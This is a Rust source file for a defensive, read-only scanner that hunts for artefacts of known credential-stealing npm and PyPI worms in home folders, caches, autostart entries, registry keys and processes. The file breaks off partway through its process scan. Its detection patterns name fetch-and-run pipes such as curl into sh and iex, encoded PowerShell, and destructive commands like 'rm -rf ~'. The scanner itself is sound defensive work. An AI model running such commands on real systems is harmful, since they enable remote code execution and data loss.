//! Offline scan for signs of known credential-stealing worms.
//!
//! Read-only. Findings carry a place and a reason, never file contents, because
//! the files read here can hold secrets.

use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::{self, Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::process::Stdio;

use serde_json::Value;

use crate::baseline::{self, Area};
use crate::lockfile::{self, Package};
use crate::{clean, python, system};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Level {
    /// Matches a published sign of a known worm.
    Known,
    /// Unusual or auto-running. Often legitimate, worth a look.
    Review,
}

#[derive(Debug, PartialEq, Eq)]
pub struct Finding {
    pub level: Level,
    pub place: String,
    pub reason: String,
}

#[derive(Default)]
struct Advisory {
    id: String,
    versions: HashSet<String>,
    /// Every version is malicious.
    all: bool,
    /// Has version ranges this tool does not evaluate.
    ranges: bool,
}

#[derive(Default)]
pub struct Report {
    pub findings: Vec<Finding>,
    pub errors: Vec<(String, String)>,
    /// Packages seen, by ecosystem.
    pub packages_seen: HashMap<Ecosystem, usize>,
    /// What starts by itself, for each area that was scanned.
    pub areas: Vec<Area>,
    /// What was looked at on Windows, so that an empty answer is noticed.
    pub windows_seen: Vec<(&'static str, usize)>,
    advisories: HashMap<(Ecosystem, String), Vec<Advisory>>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Ecosystem {
    Npm,
    PyPI,
}

impl Ecosystem {
    /// The name in OSV records.
    pub fn name(self) -> &'static str {
        match self {
            Ecosystem::Npm => "npm",
            Ecosystem::PyPI => "PyPI",
        }
    }

    fn key(self, package: &str) -> (Self, String) {
        let name = match self {
            Ecosystem::Npm => package.to_string(),
            Ecosystem::PyPI => python::normalise(package),
        };
        (self, name)
    }
}

/// Whether a package is in use, or only in a download cache.
#[derive(Clone, Copy, PartialEq)]
enum State {
    Used,
    Cached,
}

/// Files the worms create in the home folder.
const HOME_ARTEFACTS: &[(&str, &str)] = &[
    (".config/gh-token-monitor", TOKEN_MONITOR),
    (
        "Library/LaunchAgents/com.user.gh-token-monitor.plist",
        TOKEN_MONITOR,
    ),
    (
        ".config/systemd/user/gh-token-monitor.service",
        TOKEN_MONITOR,
    ),
    (
        ".config/systemd/user/kitty-monitor.service",
        "Mini Shai-Hulud background service",
    ),
    (".config/.miasma", "Miasma's own folder"),
    (".cheopis", "AI Hulud's own folder"),
    (
        ".config/systemd/user/miasma-monitor.service",
        "Miasma background service",
    ),
    (
        "Library/LaunchAgents/com.user.update-monitor.plist",
        "Miasma background service, runs commands from its makers",
    ),
    (".local/share/NodeJS/sync.js", "Miasma payload"),
    (
        "Library/Application Support/NodeJS/sync.js",
        "Miasma payload",
    ),
    (".config/node/sync.js", "Miasma payload"),
    (
        ".config/systemd/user/systemd-fontcached.service",
        "DirtyBlanket background service",
    ),
    (
        ".config/systemd/user/systemd-fontrenderd.service",
        "DirtyBlanket background service",
    ),
    (
        ".config/systemd/systemd-fontcached",
        "DirtyBlanket backdoor",
    ),
    (
        ".config/systemd/systemd-fontrenderd",
        "DirtyBlanket's own folder",
    ),
    ("AppData/Local/NodeJS/sync.js", "Miasma payload"),
    (
        "AppData/Roaming/Microsoft/CryptnetUrlCache/Content/msrt.dat",
        "Miasma's own file",
    ),
];

/// Names that Miasma uses but that could also belong to something else.
const HOME_LOOKALIKES: &[&str] = &[
    ".config/index.js",
    ".config/systemd/user/update-monitor.service",
    ".local/share/updater/update.py",
];
const PROJECT_LOOKALIKES: &[&str] = &[".github/setup.js", ".claude/index.js"];
const LOOKALIKE: &str = "has the name of a file that Miasma creates";
const TOKEN_MONITOR: &str = "Mini Shai-Hulud token monitor, runs a payload if a token is revoked";

/// Files the worms create in projects and packages, matched on the path's end.
const PROJECT_ARTEFACTS: &[(&str, &str)] = &[
    ("bun_environment.js", "Shai-Hulud 2.0 payload name"),
    ("setup_bun.js", "Shai-Hulud 2.0 loader name"),
    ("router_init.js", "Mini Shai-Hulud payload name"),
    (
        ".claude/router_runtime.js",
        "Mini Shai-Hulud payload, started by Claude Code",
    ),
    (
        ".claude/setup.mjs",
        "ChainDrop loader, started by Claude Code",
    ),
    (".vscode/setup.mjs", "ChainDrop loader, started by VS Code"),
    (
        ".claude/math_init.js",
        "ChainDrop payload, started from an editor",
    ),
    (
        "INJECT_PTH.pth",
        "Miasma loader, runs whenever Python starts",
    ),
    (
        ".github/workflows/shai-hulud-workflow.yml",
        "Shai-Hulud workflow",
    ),
];

/// Names that identify a worm in a script, a hook or a running process.
const KNOWN_NAMES: &[&str] = &[
    "gh-token-monitor",
    "kitty-monitor",
    "bun_environment.js",
    "setup_bun.js",
    ".claude/router_runtime.js",
    ".claude/setup.mjs",
    ".vscode/setup.mjs",
    "miasma-monitor",
    ".local/share/updater/update.py",
    ".github/setup.js",
    ".claude/math_init.js",
    "systemd-fontcached",
    "systemd-fontrenderd",
    "hellscripter/install-scripts",
    "NodeJS/sync.js",
    ".cheopis/",
];

/// GitHub Actions that AI Hulud adds to workflows, from an account it controls.
/// The names are plain enough that others could use them.
const WORM_ACTIONS: &[&str] = &[
    "/deploy-pipeline-action@",
    "/deploy-hook-action@",
    "/deploy-utils-action@",
];
/// Secrets that AI Hulud hands to its action.
const WORM_ACTION_SECRETS: &[&str] = &["OPS_GITHUB_TOKEN", "DEPLOY_PAT"];

const SHELL_FILES: &[&str] = &[
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".config/fish/config.fish",
];

/// PowerShell runs these at every start. OneDrive often moves Documents.
const POWERSHELL_DIRS: &[&str] = &[
    "Documents/WindowsPowerShell",
    "Documents/PowerShell",
    "OneDrive/Documents/WindowsPowerShell",
    "OneDrive/Documents/PowerShell",
];
const POWERSHELL_FILES: &[&str] = &["profile.ps1", "Microsoft.PowerShell_profile.ps1"];

/// Folders whose files start automatically.
const AUTOSTART_DIRS: &[&str] = &[
    "Library/LaunchAgents",
    ".config/systemd/user",
    ".config/autostart",
    "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup",
];

/// The same for the whole machine. A worm needs administrator rights to add one.
const SYSTEM_AUTOSTART_DIRS: &[&str] = &[
    "/Library/LaunchAgents",
    "/Library/LaunchDaemons",
    "/etc/systemd/system",
    "/etc/xdg/autostart",
    "/etc/cron.d",
    "/etc/profile.d",
];

/// Files that can make other programs run something, or let someone in. They are
/// only compared with the saved list.
const COMPARED_FILES: &[&str] = &[".gitconfig", ".config/git/config", ".ssh/authorized_keys"];

/// Settings files of coding tools with commands that run on their own.
const HOOK_SETTINGS: &[(&str, &str)] = &[
    (".claude/settings.json", "Claude Code"),
    (".claude/settings.local.json", "Claude Code"),
    (".gemini/settings.json", "Gemini CLI"),
];

const GLOBAL_PACKAGES: &[&str] = &[
    ".npm-global/lib/node_modules",
    ".bun/install/global/node_modules",
    ".config/yarn/global",
    "AppData/Roaming/npm/node_modules",
    "AppData/Local/Yarn/Data/global",
    "AppData/Local/pnpm/global",
];

/// Folders with Python installations, each with its packages in
/// `lib/python*/site-packages`, or on Windows in `Lib\site-packages`.
const PYTHONS: &[&str] = &[
    ".local",
    ".pyenv/versions/*",
    ".local/share/uv/tools/*",
    ".local/share/uv/python/*",
    ".local/pipx/venvs/*",
    ".local/share/pipx/venvs/*",
    "miniconda3",
    "anaconda3",
    "miniforge3",
    // Windows: python.org installers, the install manager, --user, uv and pipx.
    "AppData/Local/Programs/Python/*",
    "AppData/Local/Python/*",
    "AppData/Roaming/Python/*",
    "AppData/Roaming/uv/data/tools/*",
    "AppData/Roaming/uv/data/python/*",
    "AppData/Local/pipx/pipx/venvs/*",
    "pipx/venvs/*",
];

/// Defender's own tasks name the folder of its current version, which changes with
/// every update. Only administrators can write there, so the version is left out of
/// the saved list. Any other change to the command still counts.
fn without_defender_version(line: &str) -> String {
    const FOLDER: &str = r"C:\ProgramData\Microsoft\Windows Defender\Platform\";
    if let Some((before, after)) = line.split_once(FOLDER) {
        if let Some((version, rest)) = after.split_once('\\') {
            let plain = |c: char| c.is_ascii_digit() || c == '.' || c == '-';
            if version.starts_with(|c: char| c.is_ascii_digit()) && version.chars().all(plain) {
                return format!("{before}{FOLDER}*\\{rest}");
            }
        }
    }
    line.to_string()
}

/// Prints one `pid name command` line per process. Uses no PowerShell modules,
/// because a worm can put a fake one in the user's module folder.
#[cfg(not(target_os = "linux"))]
const WINDOWS_PROCESSES: &str = r"$ErrorActionPreference = 'Stop'
foreach ($p in ([wmisearcher]'select ProcessId, Name, CommandLine from Win32_Process').Get()) {
  [Console]::WriteLine((('{0} {1} {2}' -f $p.ProcessId, $p.Name, $p.CommandLine) -replace '[\r\n]+', ' '))
}";

/// Prints one `key<TAB>name<TAB>command` line per program that the registry
/// starts at sign-in, or whenever a command prompt opens (AutoRun).
const WINDOWS_AUTOSTART: &str = r"$ErrorActionPreference = 'Stop'
$run = 'Software\Microsoft\Windows\CurrentVersion\Run'
$run32 = 'Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run'
$cmd = 'Software\Microsoft\Command Processor'
foreach ($root in [Microsoft.Win32.Registry]::CurrentUser, [Microsoft.Win32.Registry]::LocalMachine) {
  foreach ($path in $run, ($run + 'Once'), $run32, ($run32 + 'Once'), $cmd) {
    $key = $root.OpenSubKey($path)
    if ($key) {
      foreach ($name in $key.GetValueNames()) {
        if ($path -ne $cmd -or $name -eq 'AutoRun') {
          $line = '{0}\{1}{2}{3}{2}{4}' -f $root.Name, $path, [char]9, $name, $key.GetValue($name)
          [Console]::WriteLine(($line -replace '[\r\n]+', ' '))
        }
      }
    }
  }
}";

fn powershell(script: &str) -> io::Result<String> {
    let out = system("powershell.exe")
        .args(["-NoLogo", "-NoProfile", "-NonInteractive", "-Command"])
        .arg(script)
        .stdin(Stdio::null())
        .output()?;
    // The error text is not passed on: it could quote a command line.
    if !out.status.success() {
        return Err(io::Error::other("PowerShell could not read this"));
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

const SKIP_DIRS: &[&str] = &["target"];
const MAX_DEPTH: usize = 40;
const MAX_FILE: u64 = 64 * 1024 * 1024;

/// Read a regular file, following links. `None` if it does not exist.
pub(crate) fn read(path: &Path) -> io::Result<Option<String>> {
    let meta = match fs::metadata(path) {
        Ok(meta) => meta,
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(e),
    };
    if !meta.is_file() {
        return Err(io::Error::other("not a regular file"));
    }
    let mut bytes = Vec::new();
    fs::File::open(path)?
        .take(MAX_FILE + 1)
        .read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX_FILE {
        return Err(io::Error::other("file is too large"));
    }
    Ok(Some(String::from_utf8_lossy(&bytes).into_owned()))
}

/// The last part of a file, where a wheel lists the names of its files.
fn read_end(path: &Path) -> io::Result<Vec<u8>> {
    const END: u64 = 1024 * 1024;
    let mut file = fs::File::open(path)?;
    let start = file.metadata()?.len().saturating_sub(END);
    file.seek(SeekFrom::Start(start))?;
    let mut bytes = Vec::new();
    file.take(END).read_to_end(&mut bytes)?;
    Ok(bytes)
}

/// Whether this process id still belongs to a known worm. Ids get reused.
pub(crate) fn is_worm_process(pid: &str) -> io::Result<bool> {
    let mut report = Report::default();
    report.scan_processes(&processes()?);
    let place = format!("process {pid}");
    let known = report.findings.iter().filter(|f| f.level == Level::Known);
    Ok(known.into_iter().any(|f| f.place == place))
}

/// One `pid command` line per running process.
#[cfg(target_os = "linux")]
fn processes() -> io::Result<String> {
    // Read /proc, because `ps` options differ between distributions.
    let mut listing = String::new();
    for entry in fs::read_dir("/proc")? {
        let entry = entry?;
        let pid = entry.file_name().to_string_lossy().into_owned();
        if !pid.bytes().all(|b| b.is_ascii_digit()) {
            continue;
        }
        // A process can end between listing it and reading it.
        if let Ok(command) = fs::read(entry.path().join("cmdline")) {
            let command = String::from_utf8_lossy(&command).replace(['\0', '\n'], " ");
            listing.push_str(&format!("{pid} {command}\n"));
        }
    }
    Ok(listing)
}

#[cfg(not(target_os = "linux"))]
fn processes() -> io::Result<String> {
    if cfg!(windows) {
        return powershell(WINDOWS_PROCESSES);
    }
    let out = system("ps").args(["-axo", "pid=,command="]).output()?;
    if !out.status.success() {
        return Err(io::Error::other("ps failed"));
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

/// The command with Windows slashes turned around. JSON doubles them.
fn plain_slashes(command: &str) -> String {
    command.replace('\\', "/").replace("//", "/")
}

fn known_name(command: &str) -> Option<&'static str> {
    let command = plain_slashes(command);
    let found = KNOWN_NAMES.iter().find(|name| command.contains(**name));
    found.copied()
}

/// Why a line of a script or service looks wrong, if it does.
fn suspicious(line: &str) -> Option<(Level, String)> {
    if let Some(name) = known_name(line) {
        return Some((Level::Known, format!("mentions {name}, used by a worm")));
    }
    let words = |list: &[&str]| list.iter().any(|w| line.contains(w));
    let into_shell = ["| sh", "|sh", "| bash", "|bash", "| zsh", "| node", "| bun"];
    // PowerShell ignores case.
    let lower = line.to_lowercase();
    let any = |list: &[&str]| list.iter().any(|w| lower.contains(w));
    let fetch = [
        "irm ",
        "iwr ",
        "curl ",
        "wget ",
        "invoke-restmethod",
        "invoke-webrequest",
        "downloadstring",
    ];
    let run = ["iex ", "iex(", "|iex", "| iex", "invoke-expression"];
    let reason = if words(&["curl ", "wget "]) && words(&into_shell) || any(&fetch) && any(&run) {
        "downloads code and runs it"
    } else if line.contains("base64") && words(&into_shell) {
        "decodes hidden code and runs it"
    } else if lower.contains("powershell") && any(&[" -enc ", " -encodedcommand "]) {
        "runs hidden PowerShell code"
    } else if line.contains("api.github.com") {
        "contacts the GitHub API automatically"
    } else if words(&["shutdown -h", "shutdown now", "rm -rf ~", "rm -rf $HOME"]) {
        "shuts down the machine or deletes files (s1ngularity added a shutdown line)"
    } else {
        return None;
    };
    Some((Level::Review, reason.to_string()))
}

/// Install scripts of Shai-Hulud 2.0 and ChainDrop.
pub(crate) fn known_install_script(script: &str) -> bool {
    script.contains("setup_bun.js") || script.trim() == "node setup.mjs"
}

impl Report {
    pub fn advisory_count(&self, ecosystem: Ecosystem) -> usize {
        let of_this = self.advisories.iter().filter(|(key, _)| key.0 == ecosystem);
        of_this.map(|(_, records)| records.len()).sum()
    }

    fn add(&mut self, level: Level, place: impl ToString, reason: impl Into<String>) {
        let finding = Finding {
            level,
            place: place.to_string(),
            // Package names and versions come from scanned files.
            reason: clean(&reason.into()),
        };
        if !self.findings.contains(&finding) {
            self.findings.push(finding);
        }
    }

    fn error(&mut self, place: impl ToString, why: impl ToString) {
        self.errors.push((place.to_string(), why.to_string()));
    }

    fn read(&mut self, path: &Path) -> Option<String> {
        read(path).unwrap_or_else(|e| {
            self.error(path.display(), e);
            None
        })
    }

    /// Children of a folder in name order. A missing folder has none.
    fn list(&mut self, dir: &Path) -> Vec<PathBuf> {
        let entries = match fs::read_dir(dir) {
            Ok(entries) => entries,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Vec::new(),
            Err(e) => {
                self.error(dir.display(), e);
                return Vec::new();
            }
        };
        let mut paths = Vec::new();
        for entry in entries {
            match entry {
                Ok(entry) => paths.push(entry.path()),
                Err(e) => self.error(dir.display(), e),
            }
        }
        paths.sort();
        paths
    }

    fn scan_script(&mut self, place: &str, text: &str) {
        for (number, line) in text.lines().enumerate() {
            if line.trim_start().starts_with('#') {
                continue;
            }
            if let Some((level, reason)) = suspicious(line) {
                self.add(level, format!("{place}:{}", number + 1), reason);
            }
        }
    }

    fn scan_script_file(&mut self, path: &Path) {
        if let Some(text) = self.read(path) {
            self.scan_script(&path.display().to_string(), &text);
        }
    }

    /// Remember something that starts by itself, for the saved list.
    fn note(&mut self, path: &Path, text: Option<&str>) {
        // Packages bring their own settings, which nothing starts.
        if in_node_modules(path) {
            return;
        }
        if let Some(area) = self.areas.last_mut() {
            area.note(path, text.map(baseline::hash));
        }
    }

    /// The same for something on Windows that is not a file. Its name is free
    /// text, so it is never taken for a path inside a package.
    fn note_entry(&mut self, place: &str, command: &str) {
        if let Some(area) = self.areas.last_mut() {
            area.note(Path::new(place), Some(baseline::hash(command)));
        }
    }

    /// Scan a script that starts by itself, and note it for the saved list.
    fn scan_autostart_file(&mut self, path: &Path) {
        let text = self.read(path);
        if let Some(text) = &text {
            // Windows shortcuts and some scripts store text as UTF-16. Without
            // the zero bytes it reads as plain text.
            self.scan_script(&path.display().to_string(), &text.replace('\0', ""));
        }
        if text.is_some() || fs::symlink_metadata(path).is_ok() {
            self.note(path, text.as_deref());
        }
    }

    /// Files in a folder and one level below it. systemd also starts what is in
    /// folders such as `default.target.wants` and `name.service.d`.
    fn scan_autostart_dir(&mut self, dir: &Path) {
        for path in self.list(dir) {
            if !path.is_dir() {
                self.scan_autostart_file(&path);
            } else if !path.is_symlink() {
                for path in self.list(&path) {
                    if !path.is_dir() {
                        self.scan_autostart_file(&path);
                    }
                }
            }
        }
    }

    pub fn scan_home(&mut self, home: &Path) {
        self.areas.push(Area::new("home folder", home));
        for (rel, reason) in HOME_ARTEFACTS {
            let path = home.join(rel);
            match fs::symlink_metadata(&path) {
                Ok(_) => self.add(Level::Known, path.display(), *reason),
                Err(e) if e.kind() == io::ErrorKind::NotFound => {}
                Err(e) => self.error(path.display(), e),
            }
        }
        for rel in HOME_LOOKALIKES {
            let path = home.join(rel);
            if path.is_file() {
                self.add(Level::Review, path.display(), LOOKALIKE);
            }
        }
        for rel in SHELL_FILES {
            self.scan_autostart_file(&home.join(rel));
        }
        for rel in COMPARED_FILES {
            let path = home.join(rel);
            if let Some(text) = self.read(&path) {
                self.note(&path, Some(&text));
            }
        }
        // Only on Windows: on a Mac, looking in Documents asks for permission.
        if cfg!(windows) {
            for dir in POWERSHELL_DIRS {
                for file in POWERSHELL_FILES {
                    self.scan_autostart_file(&home.join(dir).join(file));
                }
            }
        }
        for rel in AUTOSTART_DIRS {
            self.scan_autostart_dir(&home.join(rel));
        }
        for (file, tool) in HOOK_SETTINGS {
            self.scan_hooks(&home.join(file), tool, false);
        }
        for rel in GLOBAL_PACKAGES {
            self.walk(&home.join(rel), 0);
        }
        for version in self.list(&home.join(".nvm/versions/node")) {
            self.walk(&version.join("lib/node_modules"), 0);
        }
        for version in self.list(&home.join("AppData/Roaming/nvm")) {
            if version.is_dir() {
                self.walk(&version.join("node_modules"), 0);
            }
        }
        for rel in PYTHONS {
            match rel.strip_suffix("/*") {
                Some(parent) => {
                    for dir in self.list(&home.join(parent)) {
                        self.scan_python(&dir);
                    }
                }
                None => self.scan_python(&home.join(rel)),
            }
        }
        // Python's own user folder on macOS.
        for version in self.list(&home.join("Library/Python")) {
            self.scan_python(&version);
        }
        self.scan_caches(home);
    }

    /// Installed packages of one Python installation.
    fn scan_python(&mut self, root: &Path) {
        if !root.is_dir() {
            return;
        }
        if cfg!(windows) {
            self.walk(&root.join(r"Lib\site-packages"), 0);
            // Packages installed with --user.
            self.walk(&root.join("site-packages"), 0);
            return;
        }
        for lib in self.list(&root.join("lib")) {
            if lib
                .file_name()
                .is_some_and(|n| n.to_string_lossy().starts_with("python"))
            {
                self.walk(&lib.join("site-packages"), 0);
                // Debian and Ubuntu use this name for system packages.
                self.walk(&lib.join("dist-packages"), 0);
            }
        }
    }

    /// Packages that package managers have downloaded. This shows that a
    /// package was fetched, not that it was installed or ran.
    fn scan_caches(&mut self, home: &Path) {
        for cache in [".npm", "AppData/Local/npm-cache"] {
            self.scan_npm_cache(&home.join(cache).join("_cacache/index-v5"));
            for run in self.list(&home.join(cache).join("_npx")) {
                self.walk(&run.join("node_modules"), 0);
            }
        }
        for cache in [
            "Library/Caches/Yarn/v6",
            ".cache/yarn/v6",
            "AppData/Local/Yarn/Cache/v6",
        ] {
            for entry in self.list(&home.join(cache)) {
                self.scan_unpacked(&entry.join("node_modules"));
            }
        }
        for cache in [".yarn/berry/cache", "AppData/Local/Yarn/Berry/cache"] {
            self.scan_yarn_archives(&home.join(cache));
        }
        for store in [
            "Library/pnpm/store",
            ".local/share/pnpm/store",
            ".pnpm-store",
            "AppData/Local/pnpm/store",
        ] {
            for version in self.list(&home.join(store)) {
                self.scan_pnpm_store(&version);
            }
        }
        self.scan_unpacked(&home.join(".bun/install/cache"));
        for cache in [
            "Library/Caches/pip",
            ".cache/pip",
            "AppData/Local/pip/Cache",
        ] {
            for folder in ["http-v2", "http"] {
                self.scan_pip_cache(&home.join(cache).join(folder));
            }
        }
        for cache in [".cache/uv", "Library/Caches/uv", "AppData/Local/uv/cache"] {
            for archive in self.list(&home.join(cache).join("archive-v0")) {
                if !archive.is_dir() {
                    continue;
                }
                for path in self.list(&archive) {
                    self.check_installed(&path, State::Cached);
                }
            }
        }
    }

    /// Every file below a cache folder. Links are not followed.
    fn cache_files(&mut self, dir: &Path) -> Vec<PathBuf> {
        let mut files = Vec::new();
        let mut folders = vec![dir.to_path_buf()];
        while let Some(folder) = folders.pop() {
            for path in self.list(&folder) {
                match fs::symlink_metadata(&path) {
                    Ok(meta) if meta.is_dir() => folders.push(path),
                    Ok(meta) if meta.is_file() => files.push(path),
                    Ok(_) => {}
                    Err(e) => self.error(path.display(), e),
                }
            }
        }
        files
    }

    fn scan_npm_cache(&mut self, index: &Path) {
        for path in self.cache_files(index) {
            for (name, version) in lockfile::npm_cache(&self.read(&path).unwrap_or_default()) {
                self.check_package(&path, Ecosystem::Npm, &name, &version, State::Cached);
            }
        }
    }

    /// Unpacked packages directly in `dir`, or one level down in a scope.
    fn scan_unpacked(&mut self, dir: &Path) {
        for path in self.list(dir) {
            let name = path.file_name().unwrap_or_default().to_string_lossy();
            // Bun links each version from a folder named after the package.
            if path.is_symlink() || !path.is_dir() {
                continue;
            }
            if name.starts_with('@') && !name[1..].contains('@') {
                self.scan_unpacked(&path);
            } else {
                self.check_cached_manifest(&path.join("package.json"));
            }
        }
    }

    /// A JSON file with the name and version of one cached npm package.
    fn check_cached_manifest(&mut self, path: &Path) {
        let Some(text) = self.read(path) else { return };
        let Ok(manifest) = serde_json::from_str::<Value>(&text) else {
            return self.error(path.display(), "not valid JSON");
        };
        if let (Some(name), Some(version)) =
            (manifest["name"].as_str(), manifest["version"].as_str())
        {
            self.check_package(path, Ecosystem::Npm, name, version, State::Cached);
        }
    }

    /// Yarn 2 and later keep one zip file per package.
    fn scan_yarn_archives(&mut self, dir: &Path) {
        for path in self.list(dir) {
            let file = path.file_name().unwrap_or_default().to_string_lossy();
            if !file.ends_with(".zip") {
                continue;
            }
            match read_end(&path) {
                Ok(bytes) => {
                    if let Some((name, version)) = lockfile::yarn_archive(&file, &bytes) {
                        self.check_package(&path, Ecosystem::Npm, &name, &version, State::Cached);
                    }
                }
                Err(e) => self.error(path.display(), e),
            }
        }
    }

    /// Up to version 10, pnpm keeps one JSON file per package beside the package
    /// contents. Version 11 has a database instead.
    fn scan_pnpm_store(&mut self, dir: &Path) {
        let database = dir.join("index.db");
        if database.exists() {
            return self.scan_pnpm_database(&database);
        }
        // Version 10 has a folder for these files, older ones mix them in.
        let index = dir.join("index");
        let folder = if index.is_dir() {
            index
        } else {
            dir.join("files")
        };
        for path in self.cache_files(&folder) {
            if path.extension().is_some_and(|e| e == "json") {
                self.check_cached_manifest(&path);
            }
        }
    }

    /// Uses the system's own sqlite3, which never writes to the store this way.
    fn scan_pnpm_database(&mut self, path: &Path) {
        let mut address = String::from("file:");
        for byte in path.to_string_lossy().bytes() {
            match byte {
                b'/' | b'.' | b'-' | b'_' => address.push(byte as char),
                _ if byte.is_ascii_alphanumeric() => address.push(byte as char),
                _ => address.push_str(&format!("%{byte:02X}")),
            }
        }
        address.push_str("?immutable=1");
        let out = system("sqlite3")
            // Without -init, sqlite3 runs commands from ~/.sqliterc.
            .args(["-batch", "-init", "/dev/null", "-readonly"])
            .arg(address)
            .arg("SELECT key FROM package_index")
            .output();
        match out {
            Ok(out) if out.status.success() => {
                for line in String::from_utf8_lossy(&out.stdout).lines() {
                    if let Some((name, version)) = lockfile::pnpm_key(line) {
                        self.check_package(path, Ecosystem::Npm, &name, &version, State::Cached);
                    }
                }
            }
            Ok(_) => self.error(path.display(), "sqlite3 could not read this pnpm store"),
            Err(e) if e.kind() == io::ErrorKind::NotFound => {
                self.error(path.display(), "reading this pnpm store needs sqlite3");
            }
            Err(e) => self.error(path.display(), e),
        }
        // Packages that pnpm has not moved into the database itself yet.
        let recent = path.with_file_name("index.db-wal");
        if fs::metadata(&recent).is_ok_and(|meta| meta.len() > 0) {
            let why = "newest packages not checked, because pnpm has not finished saving them";
            self.error(recent.display(), why);
        }
    }

    fn scan_pip_cache(&mut self, dir: &Path) {
        for path in self.cache_files(dir) {
            match read_end(&path) {
                Ok(bytes) => {
                    if let Some((name, version)) = python::wheel(&bytes) {
                        let pypi = Ecosystem::PyPI;
                        self.check_package(&path, pypi, &name, &version, State::Cached);
                    }
                }
                Err(e) => self.error(path.display(), e),
            }
        }
    }

    /// An installed Python package is known by the name of its metadata folder.
    fn check_installed(&mut self, path: &Path, state: State) {
        let name = path.file_name().unwrap_or_default().to_string_lossy();
        if let Some((name, version)) = python::installed(&name) {
            self.check_package(path, Ecosystem::PyPI, &name, &version, state);
        }
    }

    /// Live state of this machine: crontab, running processes, linger and
    /// system-wide npm packages.
    pub fn scan_system(&mut self) {
        if cfg!(windows) {
            return self.scan_windows();
        }
        self.areas.push(Area::new("system", Path::new("/")));
        for dir in SYSTEM_AUTOSTART_DIRS {
            self.scan_autostart_dir(Path::new(dir));
        }
        match system("crontab").arg("-l").output() {
            // A failure normally means "no crontab for this user".
            Ok(out) if out.status.success() => {
                let text = String::from_utf8_lossy(&out.stdout);
                self.scan_script("crontab", &text);
                self.note(Path::new(baseline::CRONTAB), Some(&text));
            }
            // The second wording is BusyBox's, used by Alpine Linux.
            Ok(out)
                if ["no crontab", "No such file"]
                    .iter()
                    .any(|text| String::from_utf8_lossy(&out.stderr).contains(text)) => {}
            Ok(_) => self.error("crontab", "crontab -l failed"),
            // Not installed, so there is no crontab to check.
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(e) => self.error("crontab", e),
        }
        match processes() {
            Ok(listing) => self.scan_processes(&listing),
            Err(e) => self.error("running processes", e),
        }
        if cfg!(target_os = "linux") {
            if let Some(user) = std::env::var_os("USER") {
                let path = Path::new("/var/lib/systemd/linger").join(user);
                if path.exists() {
                    let reason = "your services keep running after you log out";
                    self.add(Level::Review, path.display(), reason);
                }
            }
        }
        for dir in [
            "/opt/homebrew/lib/node_modules",
            "/usr/local/lib/node_modules",
        ] {
            self.walk(Path::new(dir), 0);
        }
        for root in ["/opt/homebrew", "/usr/local", "/usr"] {
            self.scan_python(Path::new(root));
        }
    }

    /// Processes, registry autostart, scheduled tasks and shared folders.
    fn scan_windows(&mut self) {
        // No root, because most of these are not files.
        self.areas.push(Area::new("system", Path::new("")));
        match processes() {
            Ok(listing) => {
                self.scan_processes(&listing);
                self.saw("processes", listing.lines().count());
            }
            Err(e) => self.error("running processes", e),
        }
        match powershell(WINDOWS_AUTOSTART) {
            Ok(listing) => {
                let seen = self.scan_run_entries(&listing);
                self.saw("registry autostart entries", seen);
            }
            Err(e) => self.error("registry autostart entries", e),
        }
        let tasks = system("schtasks.exe")
            .args(["/query", "/xml"])
            .stdin(Stdio::null())
            .output();
        match tasks {
            Ok(out) => {
                let seen = self.scan_tasks(&String::from_utf8_lossy(&out.stdout).replace('\0', ""));
                self.saw("scheduled tasks", seen);
                // One damaged task makes the command fail after listing others.
                if !out.status.success() || seen == 0 {
                    self.error("scheduled tasks", "not all of them could be read");
                }
            }
            Err(e) => self.error("scheduled tasks", e),
        }
        let startup = r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp";
        self.scan_autostart_dir(Path::new(startup));
        self.walk(Path::new(r"C:\Program Files\nodejs\node_modules"), 0);
        // Installers for all users make one folder per version, such as Python314.
        for dir in self.list(Path::new(r"C:\Program Files")) {
            let name = dir.file_name().unwrap_or_default().to_string_lossy();
            if name.starts_with("Python") {
                self.scan_python(&dir);
            }
        }
    }

    fn saw(&mut self, what: &'static str, count: usize) {
        self.windows_seen.push((what, count));
    }

    /// Returns the number of entries. Their commands are never shown.
    fn scan_run_entries(&mut self, listing: &str) -> usize {
        let mut seen = 0;
        for line in listing.lines() {
            let mut parts = line.splitn(3, '\t');
            let (Some(key), Some(name), Some(command)) = (parts.next(), parts.next(), parts.next())
            else {
                continue;
            };
            seen += 1;
            let place = format!("registry {key}\\{name}");
            self.note_entry(&place, command);
            if let Some((level, reason)) = suspicious(&format!("{name} {command}")) {
                self.add(level, place, reason);
            }
        }
        seen
    }

    /// `schtasks /query /xml` puts each task's name in a comment above it.
    /// Returns the number of tasks.
    fn scan_tasks(&mut self, xml: &str) -> usize {
        let mut seen = 0;
        let mut task = String::from("scheduled task");
        // Only what a task runs is kept for the saved list. Windows itself keeps
        // moving the start times of some tasks.
        let mut runs: Option<String> = None;
        for line in xml.lines() {
            let line = line.trim();
            let comment = line
                .strip_prefix("<!--")
                .and_then(|l| l.strip_suffix("-->"));
            if let Some(name) = comment {
                seen += 1;
                task = format!("scheduled task {}", name.trim());
            }
            if let Some((level, reason)) = suspicious(line) {
                self.add(level, &task, reason);
            }
            if line.starts_with("<Actions") {
                runs = Some(String::new());
            }
            if let Some(text) = &mut runs {
                text.push_str(&without_defender_version(line));
                text.push('\n');
            }
            if line.ends_with("</Actions>") {
                if let Some(text) = runs.take() {
                    self.note_entry(&task, &text);
                }
            }
        }
        seen
    }

    /// Command lines can contain secrets, so only the process id is reported.
    fn scan_processes(&mut self, listing: &str) {
        for line in listing.lines() {
            let Some((pid, command)) = line.trim_start().split_once(' ') else {
                continue;
            };
            let command = plain_slashes(command);
